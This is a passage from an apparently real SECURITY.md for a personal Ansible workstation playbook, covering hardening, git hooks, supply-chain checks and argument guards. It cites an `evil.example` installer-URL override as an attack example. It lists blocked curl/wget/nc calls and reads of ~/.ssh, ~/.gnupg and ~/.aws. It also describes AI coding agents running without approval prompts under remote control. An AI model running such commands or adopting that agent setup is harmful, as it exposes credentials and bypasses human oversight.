# Security Policy

## Reporting Vulnerabilities

If you discover a security vulnerability, please report it privately via
[GitHub Security Advisories](https://github.com/dfarrell07/laptop-setup/security/advisories/new).

Do not open a public issue for security vulnerabilities.

## Scope

This is a personal workstation provisioning playbook. Security-relevant areas:

- **Ansible Vault** — secrets template in `secrets/vault.yml` (encrypt after populating)
- **SSH key management** — YubiKey FIDO2 key deployment, post-quantum key exchange
- **System hardening** — the defaults are in `roles/system/defaults/main.yml`; highlights: firewalld drop zone, sysctl hardening set,
  auditd (immutable rules, user persistence monitoring), kernel lockdown, SELinux enforcing, USBGuard, crypto policy `DEFAULT:NO-SHA1`,
  DNS-over-TLS/DNSSEC, core dump disable, io_uring restricted, kernel module blacklist, mount options
  (`/tmp`, `/dev/shm`, `/home`, `/boot`), 0700 home directories, `pam_wheel` for `su`, root account locked, inactive account lockout,
  cups-browsed/avahi/NFS masking, optional AIDE and weekly setuid scan, chrony NTS, dnf-automatic. Corporate-managed (CSB-detected)
  hosts skip chrony time sync and the DNS-over-TLS drop-in; RHEL CSB also skips dnf-automatic (IT applies updates there), boot config
  and firewall zones (Fedora hybrid CSB keeps them).
  Opportunistic DoT with `allow-downgrade` DNSSEC lets an on-path attacker force plain DNS; set `system_dot_mode: yes` and
  `system_dnssec_mode: yes` for strict enforcement (breaks captive portals)
- **Git security** — `core.fsmonitor=false`, `safe.bareRepository=explicit`, `transfer.fsckObjects=true`, `protocol.file.allow=user`,
  SSH commit signing, gitleaks pre-commit, `core.hooksPath` guard (CI and hooks)
- **Claude Code isolation** — instance separation, sandbox config (Bash sandbox off unless `claude_sandbox_enabled`), deny lists
  for credential paths and other instances' data, settings self-modify protection, API endpoint guard, telemetry controls,
  `enableAllProjectMcpServers=false`, auditd monitoring. Sessions run without approval prompts (`claude_default_mode:
  bypassPermissions`, Codex `codex_approval_policy: never` with `danger-full-access`). Deny rules guard only Claude's Read/Edit
  tools and the literal `sudo`/`su` prefix; Bash and Codex run with the user's full rights, so the effective boundary is the Unix
  account, and secrets behind a YubiKey touch (vault, FIDO2 SSH) stay gated. `crossSessionInbound: accept` delivers messages from
  any session on the account, including prompting-mode ones, without review (`claude_cross_session_inbound: hold` restores the check).
  Every Claude launcher passes `--remote-control` and `~/.claude` and `~/.claude-per2` start with `remoteControlAtStartup`, so
  whoever holds the owner's claude.ai session can drive these bypass-mode sessions from the web or the phone (turn it off in
  `/config` by choosing false, which the next run keeps; "default" deletes the key and the next run sets it again). Extra
  homes (`claude_extra_config_dirs`, another person's login) are not given it; one set up before 2026-11-25 kept it
  from the old policy, so turn it off in that home's `/config`.
  `agent_getty_pairs` (default off) keeps remote-control daemons running from login: anyone holding the owner's claude.ai or
  ChatGPT session can then start a session in `agent_getty_dir` with nobody at the console (docs/agent-getty.md)
- **Supply chain** — `.npmrc ignore-scripts=true`, vendored and verified Ansible collections, SHA256-verified
  binary downloads, oh-my-zsh pinned to a commit, Go module checksum verification (see "Go Module Supply Chain").
  macOS tools without release binaries (SketchyBar, JankyBorders: `packages_macos_source_builds`) are built as the
  user from their GitHub tag tarball, SHA256-verified before extraction; no Homebrew tap, no network during the build
- **CI supply chain** — actionlint, zizmor and gitleaks run as SHA256-verified binary downloads (no third-party node actions); all GitHub
  Actions are SHA-pinned; OSSF Scorecard runs weekly
- **Privilege escalation** — `become_exe = /usr/bin/sudo` in `ansible.cfg` prevents PATH-based sudo trojans
- **Desktop hardening** — lock screen notifications hidden, USB automount disabled, idle lock (GNOME dconf and logind from
  `system_logind_idle_sec`; i3lock and swaylock from `desktop_wm_idle_*` in `roles/desktop/defaults/main.yml`; MacBooks from
  the same timeouts, desktop Macs exempt by owner choice: `desktop_macos_stay_unlocked`)
- **Secret scanning** — GitHub secret scanning and push protection (server-side complement to the gitleaks hook)

Audit rules watch credential directories; absent credential files stay absent so the kernel can watch their later creation. Changing
immutable audit rules (`-e 2`) requires a reboot; restarting auditd cannot unlock them.

## Cryptographic Identities Registry

| Identity | Purpose | Key ID / Comment |
| --- | --- | --- |
| Collections signing | Owner signature of vendored checksums | Placeholder; no active public key is bundled |
| Commit signing key | Commit signatures (when enforced) | SSH `ed25519-sk` signing key (default) or a GPG key |
| SSH auth key | GitHub/internal git authentication | `ed25519-sk` (§ SSH Key Rotation) |
| Vault password | Ansible Vault | Derived from YubiKey HMAC-SHA1 (§ Vault Security) |

## Git Hooks Protection (core.hooksPath)

Hooks live in `.githooks/` and run with user privileges; `make hooks` (called by `make bootstrap`) sets
`git config --local core.hooksPath .githooks`.

- `pre-commit` blocks unencrypted vault files, runs gitleaks (blocks if gitleaks is missing), lints staged YAML/shell/JSON, and checks the
  SHA256 baselines for hooks, scripts and `collections-dist/`
- `commit-msg` requires `Signed-off-by:`, enforces the `Scope: noun-phrase` convention, and requires `commit.gpgsign=true` for
  core supply-chain files when `.gpg-enforcement` is `enabled`
- `pre-push` re-checks vault encryption, signoff, signing policy and gitleaks for every pushed ref
- `prepare-commit-msg` fails when `core.hooksPath` points at a missing directory

A local `git config --local core.hooksPath /dev/null` silences hooks. CI cannot see a developer's local config; the `Git Config Guards` steps
(Repository Guards job) only verify that the `make hooks` recipe still sets `.githooks` and that no hook or commit in a PR writes
`core.hooksPath`.
**Do not override this setting.**

### Hook bypass prohibition

**Never use `git commit --no-verify` or `git push --no-verify`.** Git does not invoke hooks at all with `--no-verify`, so no hook can detect
it. The pre-commit hook guards vault encryption, secret scanning and collections integrity; tarballs modified without a matching
`collections-dist/SHA256SUMS` would otherwise reach a PR branch before CI runs. Unencrypted vault files pushed with `--no-verify` land in
history on the server before CI can reject the PR.

Compensating controls:

1. The `Vault Encryption Check` steps (Repository Guards job) run on pull requests to main and on pushes to main (feature-branch
   pushes without a PR are not scanned)
2. `All Checks Pass`, a required check on main, fails when they fail, so unencrypted secrets cannot merge
3. Other checks under it (`Secret Detection`, `Git Config Guards`) cover secrets and hook tampering

There is no safe bypass: no hook honours an environment override, and the only environment override is `SKIP_GPG_VERIFY=1` (set by CI and
by the wrapper for `--syntax-check`), which skips just the missing-key GPG check in collection verification. Fix the failing check
instead. The only exception is a CI-only workflow step, and only when the commit is entirely CI-generated, the workflow is sealed, and
earlier gates validated the content.

### Hook changes require review

Changes to `.githooks/pre-commit`, `.githooks/commit-msg`, `.githooks/prepare-commit-msg` and `.githooks/pre-push` are validated three ways:
shellcheck (syntax), a CI behavioral scan, and owner review.

- The CI scan rejects `curl`/`wget`/`nc` with URLs, `cat` of `~/.ssh`, `~/.gnupg`, `~/.aws` or gcloud paths, and credential exports
  (`AWS_*`, `GOOGLE_*`, `GCP_*`, `GITHUB_TOKEN`)
- `.github/CODEOWNERS` lists the owner. Branch protection does not require approving reviews, so review is the owner's discipline;
  required status checks, linear history, no force push and no deletion are enforced

## Supply-Chain Validation

Branch protection on main requires the aggregates `All Checks Pass` and `All Molecule Checks Pass` (and `Check Markdown Links`). Each
aggregate fails unless every job in its `needs:` succeeded; skipped or cancelled counts as failure (except Molecule scenarios skipped
because the changed paths reach none), and `scripts/test-workflow-guards.py` checks that every other job of the workflow is in that list.
Most checks are named steps of the Repository Guards and Ansible Checks jobs, each step prefixed with the check's name. The supply-chain
checks are `GPG Signature Verification` (signoff, plus signatures when enforced), `Node Lint` (signoff, commit conventions, npm lockfile),
`Secret Detection`, `Script Integrity Check` and the collections checks. A failed push to main opens or updates a `bug` issue.

## Supply-Chain Commits: -s vs -S

| Flag | Full name | Cryptographic? | Purpose | Verification |
| --- | --- | --- | --- | --- |
| `-s` | `--signoff` | No | Adds a `Signed-off-by:` text trailer | commit-msg hook and CI regex |
| `-S` | `--gpg-sign` | Yes | Signs the commit object | `git verify-commit`, GitHub verification |

`-s` alone is only text. When `.gpg-enforcement` is `enabled`, commits touching supply-chain paths (`scripts/`, `.githooks/`,
`collections-dist/`, `.github/`, `Makefile`, `roles/packages/defaults/main.yml`,
`roles/repos_dnf/defaults/main.yml`, root-level `requirements-test.lock`, `package.json`,
`package-lock.json`, `.gitleaks.toml`, `.gpg-enforcement`) need both:

```bash
git commit -s -S -m "Scripts: update verify-collections.sh"
git verify-commit HEAD
git log -1 --format=%B HEAD | grep '^Signed-off-by:'
```

With `commit.gpgsign=true` configured, `git commit -s` is enough because `-S` comes from config. Agent sessions turn
that off ([docs/agent-config.md](docs/agent-config.md) § "Agents commit unsigned"), so while `.gpg-enforcement` is
`enabled` the hooks refuse their changes to supply-chain files.

## Temporary Repository GPG Policy

`.gpg-enforcement` is currently `disabled`. Commit and push hooks and CI keep requiring `Signed-off-by:` and secret scans, but not
cryptographic commit signatures. Collection verification skips GPG while still enforcing archive SHA256, Galaxy API digests, installed
source
comparison and the complete Python manifest. Package repository signature checks and binary download verification stay active. No
authenticated owner signature is claimed while the policy is disabled.

With the policy disabled, the `GPG Signature Verification` check verifies only the `Signed-off-by:` trailer on commits touching supply-chain
files. The `*.sha256` baselines (for example `.githooks/pre-commit.sha256`) catch accidental edits only: they change in
the same commit as the file they cover, so an attacker with write access can update both.

The `Makefile` has no baseline: it changes in most PRs, and a committed hash made every PR conflict with the last merge. The risk it
guarded (Ansible started without the argument checks) is tested directly by `scripts/test-makefile-dispatch.py`: every `ansible-playbook`
call must go through `$(VERIFY_AND_RUN)` or `$(RUN_AND_STAMP)`, and the dispatcher and the `make -n` refusal must stay. A Makefile change
still needs review and the supply-chain signature rules above.

`scripts/gpg-policy.sh` parses the tracked file as data; invalid values fail checks and a missing file means `enabled`. `pre-commit` and
`commit-msg` read the staged policy (`--staged`), so an unstaged edit cannot disable signing for a commit. `pre-push` reads the
working-tree policy, so an unstaged edit to `.gpg-enforcement` can skip its push-time signature check. Disabling is an explicit repository
choice, not a `--no-verify` bypass.

To re-enable enforcement:

1. Configure a commit-signing key and register its public key on GitHub (see "GPG Key Requirements for Supply-Chain Commits")
2. Replace the collection placeholder key and signature (see "SHA256SUMS Signing Key Management")
3. Write `enabled` to `.gpg-enforcement` and stage it
4. Run `git config --local commit.gpgsign true`
5. Commit with `git commit -s -S`, then run the signature and collection checks

## GPG Key Requirements for Supply-Chain Commits

When `.gpg-enforcement` is enabled, supply-chain commits must carry a signature GitHub verifies. The dotfiles role configures SSH signing
(`gpg.format=ssh`, key `~/.ssh/id_ed25519_sk_signing.pub`); a GPG key (RSA 4096 or ed25519) also works. Set `commit.gpgsign true` and
`user.signingkey`, and register the public key on GitHub as a signing key. For GPG setup see the
[GnuPG manual](https://www.gnupg.org/documentation/manuals/gnupg/) and
[GitHub's signature verification docs](https://docs.github.com/en/authentication/managing-commit-signature-verification).

## SHA256SUMS Signing Key Management

The bundled `collections-dist/signing-key.asc` is an invalid placeholder and `SHA256SUMS.asc` is a test signature, not upstream provenance.
Importing the placeholder cannot enable verification. Replace both with a real owner public key and a signature of `SHA256SUMS` before
claiming authenticated owner signatures.

When `.gpg-enforcement` is `enabled`, `scripts/verify-collections.sh` fails if the signing key is missing. `SKIP_GPG_VERIFY=1` (CI and other
non-production checks) permits a missing key but still fails on an invalid signature when the key is present.

`scripts/verify-collections.sh` compares every installed collection entry, of any type, with the vendored tarballs (see Verification
layers below). The collections path is `./collections` then `/usr/share/ansible/collections` (root-owned, not verified); the user-writable
`~/.ansible/collections` is not searched. It also fails on a symlinked or broken `collections/` root, on anything but namespace and
collection directories at the top levels, and when a vendored collection is not installed or `collections/` has no `ansible_collections/`
(an interrupted install).

To configure a real owner signature:

1. Verify the archives against Galaxy with `scripts/verify-collections-galaxy.sh`
2. Export the owner's public signing key to `collections-dist/signing-key.asc`
3. Sign `collections-dist/SHA256SUMS` with it and replace `SHA256SUMS.asc`
4. Record the verified fingerprint in the identities registry
5. Commit the key, signature and checksums together in a signed commit

Rotate a compromised owner key by publishing its revocation, replacing the public key and signature, and updating the pinned fingerprint. A
signature authenticates owner-approved checksums; it does not establish provenance from a Galaxy maintainer. A compromised GPG
commit-signing
key is handled the same way: revoke it, remove it from GitHub, and re-sign.

## Ansible Playbook Safety

**Do not use `--start-at-task`, nor `--step`** (answering `n` at its prompt skips tasks the same way). Either skips play-level
`pre_tasks`, including the security validations, so `-e claude_install_url=https://evil.example/x.sh` could reach the installer.
Use the scoped make targets (`make dotfiles`, `make repos`, `make ssh`, `make claude`, ...); they run through
`scripts/verify-ansible-args.sh`. Do not run `ansible-playbook` directly.

The wrapper (`VERIFY_AND_RUN` in the Makefile):

- rejects `--start-at-task` and `--step` (and abbreviations), `--vault-id`, `--vault-password-file`, `--skip-tags always`, `@file` extra-vars,
  any backslash in extra-vars (Ansible decodes `\x5f`-style escapes in keys, which could hide protected names), and `-e`
  overrides of the protected variables (`_protected_keys` in `scripts/verify-ansible-args.sh`): underscore-prefixed and `ansible_*`
  names, magic variables `-e` would override, such as `inventory_hostname`, `group_names` and `omit`, `git_repos_filtered` and
  `git_repos_available_dests` (the clone list after the SSH host and work-host filters, and the clone results the pull, link and hook
  tasks run on: `-e` would outrank those `set_fact` values), and the executable locations under "Executable paths" below
- canonicalizes abbreviated long options before scanning
- turns shell tracing off and clears `BASH_XTRACEFD`, `PS4`, `SHELLOPTS`, `BASHOPTS` and 90+ other environment variables
  (`ANSIBLE_*`, `LD_*`, `PYTHON*`, `GIT_*`, Go, container and registry variables), selects the pinned vault helper only for secret tasks
  (and wrapped `ansible-vault`), and checks `HOME`
- runs `scripts/verify-collections.sh` before exec

Pre-flight reads `config.yml` once (slurp) and sets its values with `set_fact` (precedence 19, above inventory, `ansible.cfg`,
`group_vars` and `default.config.yml`) from the dict the guard parsed and checked, so nothing re-reads the file after the check and the
values are data, not templates. The dev container play (Play 3) reuses that dict from localhost, fails closed without it, and re-runs the
distrobox validators on the values it provisions with. Before that, `common/tasks/config_ssti_guard.yml` (`scripts/parse-config.py
--policy`) rejects keys that change what runs or how: `ansible_*` (`ansible_python_interpreter`, `ansible_become_exe`, ...), every
underscore-prefixed internal key, magic variables such as `omit`, facts Play 0 sets before the load (`real_user_home`, ...), the wrapper's
`_protected_keys` except `rollout_enable` and the three executable locations it may choose from an allowlist (below), and names mapped from
`vault_*` values (reserved in the shared `scripts/secret-vars.json` mapping).
It also rejects C0 and C1 control characters (tab and newline included), DEL and U+2028/U+2029 in every key and value: a NUL reaches
`/etc/sysctl.d`, where systemd reads it as a line break. `default.config.yml` is loaded by absolute path, and pre-flight refuses to run
while a copy of either file exists in `vars/`, `common/tasks/` or `common/tasks/vars/` (Ansible's relative include search tries those
first). The wrapper refuses every underscore-prefixed name in `-e`: the guard's and pre-flight's own variables (`_pf_*`) and the
computed results assert tasks hold in `vars:`, which `-e` would otherwise outrank.

**Executable paths.** `config.yml` cannot point a role at an executable of its choosing. Fixed locations are refused as keys:
`notes_transcrypt_bin_path` and `notes_transcrypt_linux_bin_path` (transcrypt receives the notes vault password), `codex_npm_prefix`
(Codex receives the Codex API key), `claude_bin_path`, `claude_queue_poller_path`, `containers_podman_bin`,
`containers_macos_machine_ensure_script` and `antigravity_bin_dir`. Others take a value from an allowlist: `dotfiles_homebrew_prefix` is
`/opt/homebrew` or `/usr/local` (it feeds launch agents' `PATH` and the git credential helper's `gh`); `desktop_sway_polkit_agent` /
`desktop_i3_polkit_agent` must be a system binary, `/usr/bin/<name>` or any depth under `/usr/libexec`, `/usr/lib` or `/usr/lib64`, with
no spaces and no `.` or `..` segments (the agent receives the user's password); `acli_site` must be an Atlassian Cloud site,
`<name>.atlassian.net`, or empty (acli logs in there with the vault token); `dotfiles_macos_python` must be a Homebrew formula name (it
is rendered unquoted into zshenv and bashrc). `system_sysctl_extra` and `system_sysctl_extra_additional` cannot set a sysctl the kernel
runs or reads as a path (`kernel.modprobe`, `kernel.poweroff_cmd`, `kernel.reboot_cmd`, `kernel.core_pattern`, `kernel.hotplug`,
`kernel.usermodehelper.*`, `fs.binfmt_misc.*`, in any spelling systemd-sysctl or procps reduce to them, and keys must be well-formed
dot-separated lowercase segments): an unprivileged module request would run such a program as root. Values written to files a root shell
sources are plain names: `system_locale` (into `/etc/locale.conf`, which Fedora's `/etc/profile.d/lang.sh` evaluates in every login
shell) must be a locale name such as `en_US.UTF-8`, `C.UTF-8` or `POSIX`, `system_keymap` (`/etc/vconsole.conf`) a keymap name, and the
TLP profile values (`/etc/tlp.d`) known names; `system_tmout` and the TLP charge thresholds are rendered through `| int`,
`/etc/default/grub` gets only booleans and the allowlisted `system_kernel_lockdown`, and `/etc/login.defs` and `/etc/default/useradd`
are parsed, not sourced. The SSH key basenames must be plain file names in `~/.ssh`, and `codex_*_config_dir` and `drive_sync_config`,
which hold secrets, must be normalized paths inside the home. `-e` cannot skip these checks: the wrapper refuses every executable
location above (the fixed ones, `dotfiles_homebrew_prefix` and the polkit agents) in `-e`, and pre-flight or the roles check the other
values again where they are used. At the point of use the notes role also requires transcrypt to be `/usr/local/bin/transcrypt`, owned
by root, not group- or other-writable, in root-owned directories that are not group- or other-writable; on macOS, where Homebrew is
owned by the user, it must be the Homebrew prefix's `bin/transcrypt`. A user preference that runs as the user with no secret, such
as `dotfiles_gh_editor`, stays free-form unless "User-level commands" below limits it (`desktop_wm_browser`, `desktop_terminal`).

**Checkout tripwire.** Ansible reads far more of the checkout than the files a play names, before any task could check them:
`group_vars/`, `host_vars/` and inventory files outrank `ansible.cfg` and the wrapper's `ANSIBLE_*` pins (a planted
`host_vars/localhost.yml` with `ansible_python_interpreter` runs every module, an `ansible_become_exe` replaces sudo and receives the
become password); role `vars/`, `defaults/` and `meta/` dependencies, the task, template and file search paths, and the `*_plugins/`,
`library/` and `module_utils/` dirs beside any playbook or role are read whatever `ANSIBLE_*_PLUGINS` says, and a filter or test
plugin there is imported as soon as templating starts. So before it starts `ansible-playbook` or `molecule` the wrapper
(`scripts/parse-config.py --vars-files`) checks git's own walk of the whole tree against `HEAD`:

- **Always refused**, because `git status` hides them: gitignored files outside the allowlist below, skip-worktree or assume-unchanged
  flags on anything but `vault.yml`, and tracked byte code. `vault.yml` itself must be the committed stub byte for byte, or one whole
  Ansible Vault file (an optional BOM and leading whitespace, a `$ANSIBLE_VAULT;1.1` or `1.2;AES256` header, then only hex lines):
  plaintext beside the encrypted vault, inline `!vault` values included, could escape whole-file protection, so it is refused
  whatever its skip-worktree bit says. Untracked `__pycache__` directories are deleted (Python would run a `.pyc`
  whose header matches the source; a cache is never needed), a symlinked one is refused, and `PYTHONDONTWRITEBYTECODE` keeps new ones
  from being written.
- **Refused for a run that executes plays** (every `ansible-playbook` target but syntax checks and task listings, and Molecule):
  untracked files outside the allowlist and index entries missing from `HEAD` (`git add -f`, `git add -N`). Molecule converges real
  roles (`make test-macos` on this host) with plugin paths of its own, from `provisioner.env` in `molecule.yml` and its defaults,
  which replace the wrapper's pins, so this check is what guards it.
- **Confirmed for an `ansible-playbook` run that executes plays**: tracked files whose content differs from `HEAD` are listed and
  need a typed `yes` on a terminal; without a terminal the run is refused. There is no override variable, since any process could set
  one. The prompt is a tripwire for unattended runs, not proof that a person confirmed: any process with a pseudo-terminal can type
  `yes`. Edits are found by hashing each file against `HEAD`, and every git call overrides `.git/config` (`core.ignorecase=false`,
  `core.precomposeunicode=false`, full stat checks, no fsmonitor), so neither a weakened stat check nor `core.ignorecase=true` hides
  an edit or a planted `Vars.yml` beside `vars.yml`; a path differing from a tracked one only in case is refused in every mode.
  Molecule tests uncommitted edits, so it does not ask.
- **Checked again last**, right before `exec` and after every prompt (typed `yes`, become password): a file planted while someone
  types is refused, and the confirmed edits must still be the same files with the same content.
- A note on stderr, never a refusal, when `HEAD` is not on `origin/main`: a local commit makes whatever it holds tracked, and the
  owner runs feature branches.
- Syntax checks and task listings never get the become password, so they accept what `git status` shows (new, staged and edited
  files) and `make gate` runs on uncommitted work, except untracked plugin code (`*_plugins/`, `library/`, `module_utils/` anywhere
  in the tree): a vars plugin beside a playbook runs even for `--syntax-check`. Replace refs (`refs/replace/`) and `info/grafts`
  are refused in every mode, and the check runs with `GIT_NO_REPLACE_OBJECTS=1`. `--` is refused: after it `--syntax-check` would be a
  playbook name. A new file needs a commit before `make test-<scenario>` runs; CI runs Molecule without the wrapper, from a clean
  checkout.

The allowlist: `config.yml`, `CLAUDE.local.md`, the Chrome bookmark list (`local_bookmarks.yml` and its backups),
`group_vars/all/local_repos.yml` (only `git_repos_local`, passing the `config.yml` template-marker and control-character checks, each
`dest` a relative path below the repos directory: no `..`, not absolute; optional `link` exactly
`~/konflux/<name>`, a fixed root so a link cannot reach PATH, hooks or config files), the
side files the vault scripts leave beside `vault.yml` and `scripts/vault-pass.sh`, and the generated or scratch directories `.venv/`,
`collections/` (checked by `verify-collections.sh`), `node_modules/`, `galaxy_cache/`, `tmp/` and `.claude/`, plus
`toolbox/migrate.lock` while it is the only file there and an empty regular file (Fedora's toolbox writes it to the working
directory when `XDG_RUNTIME_DIR` is unset) and an empty regular `galaxy_token` (`ansible-galaxy` creates one in `ANSIBLE_HOME`
when that is the checkout, as under `make worktree-prep` on macOS; one with content is refused). Anything else, such as a
scratch directory, belongs outside the checkout. For `ansible-playbook` the wrapper also sets `ANSIBLE_HOME=/` (root-owned, so no
`plugins/<type>/` can appear there); it pins every plugin path to `/dev/null` and the roles and collections paths to the checkout's,
and rejects `-i` and `-M`.
A checkout git cannot read (no git, no commit, not the top of a checkout) fails closed. The first Play 0 task repeats the check for
direct `ansible-playbook` runs; it runs no module, so it stops a plain planted interpreter or become executable, but planted Jinja
and plugins act before it.

**This is a tripwire against stray or agent-planted files, not an anchor against an attacker running as your user.** Such an attacker
can edit `.git` (hooks, config, attributes and clean filters, the index), `.venv/`, `collections/`,
`scripts/vault-pass.sh` and its `.sha256` (allowlisted by design, yet an executable Ansible runs as the vault password file), or change
a file after the last check: the check runs right before `exec`, but Ansible reads tasks, templates and role files lazily during the
run. **`.venv/` and `collections/` integrity rests on the same same-user trust as the tracked files.** The checker runs with the
root-owned system `python3 -I -S` where it has PyYAML (Fedora), so nothing in `.venv` runs the check itself, and otherwise with `.venv`'s
python under `-I -S`, so no `.pth` file runs first. Its refusal of `.pth` and `sitecustomize` files no installed package's `RECORD`
lists is only a speed bump: it proves `RECORD` and the files agree, and a planted `dist-info/RECORD` listing its own `.pth`, or an
edit to an installed module such as `yaml/__init__.py`, passes it. `verify-collections.sh` checks every file of the installed collections,
but like the checker it cannot see a change made after it ran. The `local_repos.yml` `dest` check is lexical: a symlinked directory under
`git_repos_base_dir` still redirects a clone. The fix for that class is an owner decision: provision from a clone this user cannot write
(root-owned, or on a read-only mount) whose `HEAD` is checked with `git verify-commit` against the owner's signing key, with its own
`.venv`. We recommend it for `make all` and the `sys_*` chunks once commit signing is enforced again (`.gpg-enforcement`); until then the
tripwire is the guard.

Each role also re-validates its critical inputs at the start of `main.yml` (for example, `roles/claude/tasks/main.yml` constrains
`claude_install_url` to `claude.ai` or `anthropic.com`), so a skipped `pre_tasks` does not reach the installer.

**config.yml names hosts, not trust.** A dnf repo whose URL comes from `config.yml` (the Red Hat internal repo) needs `gpgcheck`, a
signing key whose primary fingerprint is pinned in `repos_dnf_redhat_trusted_fingerprints` in `roles/repos_dnf/defaults/main.yml`,
and a fixed local `gpgkey` written only after that check. The key import reads the pins from that file at the point of use and gets
them, the key path and the validated URL through its environment, not as script text; a different value of the variable from any
other source stops the run. The fetched key is parsed by both gpg and rpm (in a scratch rpmdb); it is refused unless it is an
armored public key block, both parsers see the same keys, and every one is pinned. `includepkgs` (`repos_dnf_redhat_packages`, also
from `config.yml`) only narrows the repo; the pinned key is the control. A `redhat-internal.repo` without that shape (from before
the pins) is removed before any check can stop the run (not on CSB, where the file may be IT's). The RPM Fusion and Tailscale
pins are read from the same tracked file the same way. `tailscale-stable.repo` also points `gpgkey` at the checked key file
(`/etc/pki/rpm-gpg/RPM-GPG-KEY-laptop-setup-tailscale`), not the URL. RPM Fusion's repo files come from its release package, whose
signature is checked against the pinned key, and already use package-owned `file://` keys. The gh-cli, google-chrome,
google-cloud-cli and mullvad repos work the same way: pinned primary fingerprints, the checked key in
`/etc/pki/rpm-gpg/RPM-GPG-KEY-laptop-setup-<repo>`, refetched each run so rotated signing subkeys arrive (Chrome's package
scripts are kept from rewriting its repo file by `repo_add_once="false"` in `/etc/default/google-chrome`). The rpm keyring is
shared across repos (a key imported for one repo verifies packages from any repo), so `includepkgs` is what scopes each key to its
vendor's packages. The role pins only repo files it owns: with a repo toggle off (or gh-cli on Fedora, where gh comes from
Fedora's own repos) a repo file that a vendor package or a person added is left as it is, with its own gpgkey; turning the
toggle on replaces it with the pinned one. `config.yml` values are set as facts (precedence
19), which outrank block and task `vars:`, so in `roles/repos_dnf` and the acli tasks no block or task var feeds a
URL, path or shell: each value is computed inline or checked against its inline value before use. acli installs only from
Atlassian's SHA256-pinned rpm; the unsigned internal-mirror repo (`repos_dnf_acli_baseurl`) is retired and its repo file removed.

**User-level commands** (`scripts/parse-config.py --policy`, and the roles at the point of use): `config.yml` cannot turn a
setting into code run as the user or root, or a persistent foothold. On Linux `desktop_wm_browser` and `desktop_terminal`
(sway/i3 exec lines, `TERMINAL=`) are names from a fixed list, as on macOS: no paths, so no shells, `sudo` or `env`. The
status bars (sway/i3 and SketchyBar) run each VPN's command every 15 s, so `desktop_i3status_vpns` and `_extra` take only
read-only status commands of fixed shapes (`tailscale status`, `mullvad status`, `netbird status`, `wg show [iface]`,
`nmcli [-t] [-f FIELDS] connection show --active`, a few others), plain tokens only (one exact exception: the macOS
ExpressVPN default's `pgrep -lf` pattern). Chrome policy (written as root) is
limited to the policies the role supports. Extensions come only from the tracked `desktop_chrome_extensions_allowed`
(read from `roles/desktop/defaults/main.yml` itself; add an ID there by PR): `desktop_chrome_extensions` and `_extra`
(root-written external-extension files, which Chrome on Linux installs silently in every profile) and the extension
policies may name only those IDs, from the Chrome Web Store; an `ExtensionSettings` `*` entry may only block
(`installation_mode` blocked or removed, blocked permissions or hosts, no `runtime_allowed_hosts` or `allowed_types`).
The search-provider URL policies (Search,
Alternate, Suggest, NewTab) must be exactly a scheme, host and path in the tracked `desktop_chrome_search_urls` (exact hosts:
no subdomains such as script.google.com or sites.google.com, no redirect paths such as google.com/url) followed only by a
query, and NewTab exactly an engine's home page; no `\` (Chrome reads it as `/`), whitespace, control characters or `#`.
The Claude config dirs are `~/.claude`, `~/.claude-<name>` or `~/.config/claude`, and once resolved strictly inside the
home directory, outside the repository checkout and any git work tree. The task queue polls only repos whose owner is in
`claude_queue_trusted_repo_owners` (a real repo name, not `.` or `..`) and runs only issues by logins in
`claude_queue_trusted_authors` (both tracked in `roles/claude/defaults/main.yml` and read from that file;
`dotfiles_github_user` is `config.yml` and does not count), and it needs `claude_sandbox_enabled: true`. Extra sysctl keys
must be lowercase dot-separated segments before any normalization (the hardening template fails rather than strip a key
into another, so `vm.mmap_min_addr!` or `kernel.kptr_restrict` with a trailing space cannot become the real key), and
`vm.mmap_min_addr` must be at least 4096.

**Chunk selection** (`rollout_enable` in `config.yml`): the wrapper turns disabled chunks into `--skip-tags` and a Play 0 `always` assert
rejects a direct run that would apply one. Skipping a chunk also skips `always` guards inside it; top-level guards stay. Details:
[docs/rollout-plan.md](docs/rollout-plan.md).

## Ansible Collections Supply Chain

Four collections are vendored in `collections-dist/` (versions pinned in `requirements.yml`; archives listed in `SHA256SUMS`).

### Ansible Collections Maintainer Identity Verification

Galaxy publishes no GPG signatures, Sigstore certificates or SLSA provenance for community collections. If a maintainer's Galaxy account is
compromised, the attacker controls both the CDN tarball and the API `artifact.sha256` field, so hash verification passes. Until a real owner
key is configured, protection is: version pinning, the independent Galaxy API cross-check (catches CDN corruption only), local archive and
manifest checks, and review of every collection bump. These checks must not be described as upstream signature verification. Report a
suspected compromise to the [Galaxy security team](https://galaxy.ansible.com/security).

### Verification layers

1. **Pre-commit hook** blocks `collections-dist/*.tar.gz` changes without a `SHA256SUMS` update
2. **`make bootstrap`** and **`make collections`** run `sha256sum -c SHA256SUMS` and `scripts/verify-collections-galaxy.sh` first
3. **Runtime** `scripts/verify-collections.sh` re-verifies before every wrapped run: every entry of every installed
   collection, whatever its type or extension (extensionless modules, `meta/runtime.yml`, roles), must be in its re-extracted
   tarball with the same content, symlink target and type, and nothing else may sit in `ansible_collections/` or a namespace
   directory. Ansible's `__pycache__/*.pyc` caches are removed first, since bytecode cannot be checked against its source
   (the wrapper sets `PYTHONDONTWRITEBYTECODE=1` and clears every other `PYTHON*` variable, so `PYTHONPYCACHEPREFIX` cannot
   move bytecode out of the checked tree). The same goes for `__pycache__` beside the repo's own plugins (`roles/*/*_plugins/`,
   `library/`, `module_utils/` and their top-level forms): Ansible loads a planted `.pyc` there, so those caches are removed too, and
   a symlinked one or one holding anything but bytecode is refused. Each tarball is hashed and extracted from one private copy,
   and a group- or other-writable entry in the installed tree is refused (`make collections` installs with umask 022). The
   wrapper also sets `PYTHONSAFEPATH=1`, and every Python call in tasks, scripts, hooks and the Makefile runs with `-I`, so a
   planted `scripts/json.pyc` cannot shadow the standard library; `ANSIBLE_ROLES_PATH` is the repo's `roles/` only. It covers
   tampering before the run, not a same-uid process changing files during it: callback plugins load before Play 0, and
   modules are read when first used.
4. **CI** steps: `Collections Integrity Check` runs the Galaxy and runtime checks. The local checks (`SHA256SUMS`, archive
   extraction, runtime tree) run on every change. The live comparison, which asks Galaxy about each vendored archive, runs when a
   change touches `collections-dist/`, `requirements.yml`, `.gitattributes`, `.gitmodules`, `.gpg-enforcement`, the collection
   check scripts, or a molecule scenario's `collections.yml` or `requirements.yml`; on every push to main; and whenever a pull
   request's changed files cannot be determined, cannot be matched or are an empty list. A change to any other file skips it, and
   the job summary says so. `Galaxy Live Check` (`galaxy-live.yml`) runs the live comparison every day on main and opens or
   updates an issue when it fails, so an archive Galaxy changed after it was vendored is normally found within a day (GitHub may
